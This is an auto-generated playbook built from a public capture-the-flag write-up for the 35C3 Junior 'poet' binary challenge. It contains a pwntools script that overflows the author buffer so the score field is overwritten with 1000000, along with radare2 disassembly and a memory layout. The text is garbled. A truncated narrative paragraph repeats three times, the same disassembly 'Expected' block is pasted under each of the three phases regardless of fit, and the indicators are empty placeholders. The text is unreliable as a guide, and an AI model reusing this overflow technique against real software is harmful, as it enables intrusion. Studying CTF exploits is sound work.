# poet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0C7D52839FD007E0`
> Repository: Dvd848/CTFs
> Original path: 2018_35C3_Junior/poet.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_35C3_Junior/poet.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2018 35 C 3 Junior
**Difficulty:** 

## Description

We are looking for the poet of the year A binary file was attached.

## Concept

We are looking for the poet of the year A binary file was attached.

## Objective

Reproduce the documented solution for poet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

netcat, python, pwntools, file, radare2

## Phases

### exploitation: Solution:

Let's see what the program does: So we can enter a poem and an author, and we get graded for the poem. Let's check the disassembly: reward sounds interesting: So this is definitely where we want to get to, how does the flow take us there? So the flow is pretty simple - read the poem from the user, then read the author name, then rate the poem and if the score is exactly 0xf4240 (1000000) points - we get the flag. Let's dive into the implementation: So get_poem has a buffer overflow, since the us

Documented artifact:
root@kali:/media/sf_CTFs/35c3ctf/poet/poet# ./poet

**********************************************************
* We are searching for the poet of the year 2018.        *
* Submit your one line poem now to win an amazing prize! *
**********************************************************

Enter the poem here:
> Roses are red, my screen is blue
Who is the author of this poem?
> MS

+---------------------------------------------------------------------------+
THE POEM
Roses are red, my screen is blue
SCORED 0 POINTS.

SORRY, THIS POEM IS JUST NOT GOOD ENOUGH.
YOU MUST SCORE EXACTLY 1000000 POINTS.
TRY AGAIN!
+---------------------------------------------------------------------------+

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/poet/poet# r2 ./poet
 -- The door can see into your soul.
[0x00400680]> aa
[WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x00400680]> afl
0x004005c8    3 23           sym._init
0x004005f0    1 6            sym.imp.strcpy
0x00400600    1 6            sym.imp.puts
0x00400610    1 6            sym.imp.printf
0x00400620    1 6            sym.imp.fgets
0x00400630    1 6            sym.imp.gets
0x00400640    1 6            sym.imp.setvbuf
0x00400650    1 6            sym.imp.fopen
0x00400660    1 6            sym.imp.strtok
0x00400670    1 6            sym.imp.exit
0x00400680    1 43           entry0
0x004006b0    1 2            sym._dl_relocate_static_pie
0x004006c0    4 42   -> 37   sym.deregister_tm_clones
0x004006f0    4 58   -> 55   sym.register_tm_clones
0x00400730    3 34   -> 2
...
[0x00400680]> s sym.reward
[0x00400767]> pdf
/ (fcn) sym.reward 80
|   sym.reward ();
|           ; CALL XREF from main (0x4009f7)
|           0x00400767      53             push rbx
|

### exploitation: Solution: (command 2)

Let's see what the program does: So we can enter a poem and an author, and we get graded for the poem. Let's check the disassembly: reward sounds interesting: So this is definitely where we want to get to, how does the flow take us there? So the flow is pretty simple - read the poem from the user, then read the author name, then rate the poem and if the score is exactly 0xf4240 (1000000) points - we get the flag. Let's dive into the implementation: So get_poem has a buffer overflow, since the us

Documented artifact:
+-------------+ 0x6020a0
| actual poem | <---------- Length: 1024
+-------------+ 0x6024a0
|    author   | <---------- Length: 64
+-------------+ 0x6024e0
|   rating    | <---------- Length: 4
+-------------+ 0x6024e4

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/poet/poet# r2 ./poet
 -- The door can see into your soul.
[0x00400680]> aa
[WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x00400680]> afl
0x004005c8    3 23           sym._init
0x004005f0    1 6            sym.imp.strcpy
0x00400600    1 6            sym.imp.puts
0x00400610    1 6            sym.imp.printf
0x00400620    1 6            sym.imp.fgets
0x00400630    1 6            sym.imp.gets
0x00400640    1 6            sym.imp.setvbuf
0x00400650    1 6            sym.imp.fopen
0x00400660    1 6            sym.imp.strtok
0x00400670    1 6            sym.imp.exit
0x00400680    1 43           entry0
0x004006b0    1 2            sym._dl_relocate_static_pie
0x004006c0    4 42   -> 37   sym.deregister_tm_clones
0x004006f0    4 58   -> 55   sym.register_tm_clones
0x00400730    3 34   -> 2
...
[0x00400680]> s sym.reward
[0x00400767]> pdf
/ (fcn) sym.reward 80
|   sym.reward ();
|           ; CALL XREF from main (0x4009f7)
|           0x00400767      53             push rbx
|

### exploitation: Solution: (command 3)

Let's see what the program does: So we can enter a poem and an author, and we get graded for the poem. Let's check the disassembly: reward sounds interesting: So this is definitely where we want to get to, how does the flow take us there? So the flow is pretty simple - read the poem from the user, then read the author name, then rate the poem and if the score is exactly 0xf4240 (1000000) points - we get the flag. Let's dive into the implementation: So get_poem has a buffer overflow, since the us

```python
from pwn import *
import argparse
import os

LOCAL_PATH = "./poet"

def get_process(is_remote = False):
    if is_remote:
        return remote("{target_ip}", 22223)
    else:
        return process(LOCAL_PATH)

def send_payload(proc, payload):
    proc.sendlineafter("Enter the poem here:\n>", "A")
    proc.sendlineafter("Who is the author of this poem?\n>", payload)

parser = argparse.ArgumentParser()
parser.add_argument("-r", "--remote", help="Execute on remote server", action="store_true")
args = parser.parse_args()

p = get_process(args.remote)
payload = fit({64: p64(0x0F4240)})

send_payload(p, payload)
print p.recvall()
```

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/poet/poet# r2 ./poet
 -- The door can see into your soul.
[0x00400680]> aa
[WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x00400680]> afl
0x004005c8    3 23           sym._init
0x004005f0    1 6            sym.imp.strcpy
0x00400600    1 6            sym.imp.puts
0x00400610    1 6            sym.imp.printf
0x00400620    1 6            sym.imp.fgets
0x00400630    1 6            sym.imp.gets
0x00400640    1 6            sym.imp.setvbuf
0x00400650    1 6            sym.imp.fopen
0x00400660    1 6            sym.imp.strtok
0x00400670    1 6            sym.imp.exit
0x00400680    1 43           entry0
0x004006b0    1 2            sym._dl_relocate_static_pie
0x004006c0    4 42   -> 37   sym.deregister_tm_clones
0x004006f0    4 58   -> 55   sym.register_tm_clones
0x00400730    3 34   -> 2
...
[0x00400680]> s sym.reward
[0x00400767]> pdf
/ (fcn) sym.reward 80
|   sym.reward ();
|           ; CALL XREF from main (0x4009f7)
|           0x00400767      53             push rbx
|

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_35C3_Junior/poet.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_35C3_Junior/poet.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
